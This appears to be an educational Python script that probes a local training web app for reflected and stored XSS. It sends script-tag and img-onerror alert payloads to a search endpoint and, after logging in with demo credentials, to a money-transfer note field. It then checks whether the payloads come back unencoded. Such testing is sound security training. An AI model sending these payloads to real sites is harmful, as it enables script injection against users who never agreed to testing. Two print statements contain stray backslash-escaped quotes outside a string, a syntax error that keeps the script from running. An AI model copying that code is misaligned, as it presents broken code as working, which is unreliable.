from __future__ import annotations

import argparse
from dataclasses import dataclass

import requests
from requests import Session


"""
Educational script demonstrating reflected and stored XSS testing against the training app.

Targets:
- /search?q=... (reflected XSS)
- /transfer (message banner reflects attacker-controlled content)

This script does not execute JavaScript; instead it checks whether reflected/stored payloads
appear unencoded in the HTML response, which is often a strong indicator of XSS.
"""


@dataclass
class XssResult:
    vector: str
    endpoint: str
    reflected: bool
    status_code: int


def detect_reflection(html: str, marker: str) -> bool:
    """Simple substring-based reflection check (for demo purposes only)."""
    return marker in html


def test_search_reflected_xss(session: Session, base_url: str, payload: str) -> XssResult:
    url = f"{base_url.rstrip('/')}/search"
    resp = session.get(url, params={"q": payload})
    reflected = detect_reflection(resp.text, payload)
    return XssResult(vector=payload, endpoint="/search", reflected=reflected, status_code=resp.status_code)


def test_transfer_banner_xss(session: Session, base_url: str, username: str, password: str, note_payload: str) -> XssResult:
    # Log in first (using normal credentials).
    login_url = f"{base_url.rstrip('/')}/login"
    resp = session.post(
        login_url,
        data={"username": username, "password": password},
        allow_redirects=True,
    )
    if resp.status_code >= 400:
        raise SystemExit(f"Login failed with HTTP {resp.status_code}. Check demo credentials.")

    transfer_url = f"{base_url.rstrip('/')}/transfer"
    resp = session.post(
        transfer_url,
        data={"to_user": "bob", "amount": "10", "note": note_payload},
        allow_redirects=True,
    )

    reflected = detect_reflection(resp.text, note_payload)
    return XssResult(vector=note_payload, endpoint="/transfer", reflected=reflected, status_code=resp.status_code)


def main() -> None:
    parser = argparse.ArgumentParser(description="XSS testing script for the vulnerable training app.")
    parser.add_argument(
        "--base-url",
        default="http://127.0.0.1:5000",
        help="Base URL of the vulnerable app (default: http://127.0.0.1:5000)",
    )
    parser.add_argument(
        "--username",
        default="alice",
        help="Demo username for transfer XSS tests (default: alice)",
    )
    parser.add_argument(
        "--password",
        default="alice123",
        help="Demo password for transfer XSS tests (default: alice123)",
    )
    args = parser.parse_args()

    session = requests.Session()

    print("[*] Testing reflected XSS on /search ...")
    search_payloads = [
        "<script>alert('xss-search-1')</script>",
        "\"><img src=x onerror=alert('xss-search-2')>",
    ]
    for p in search_payloads:
        result = test_search_reflected_xss(session, args.base_url, p)
        print(
            f"  [/search q={p!r}] -> HTTP {result.status_code} -> "
            f\"reflected={'YES' if result.reflected else 'no'}\"
        )

    print("\n[*] Testing XSS vector via transfer note banner ...")
    note_payload = "<script>alert('xss-transfer')</script>"
    result = test_transfer_banner_xss(session, args.base_url, args.username, args.password, note_payload)
    print(
        f"  [/transfer note={note_payload!r}] -> HTTP {result.status_code} -> "
        f\"reflected={'YES' if result.reflected else 'no'}\"
    )

    print(
        "\n[NOTE] In a real assessment you would confirm exploitability in a browser (or headless browser), "
        "evaluate context (e.g. DOM location, CSP), and document impact (session theft, defacement, phishing, etc.)."
    )


if __name__ == "__main__":
    main()

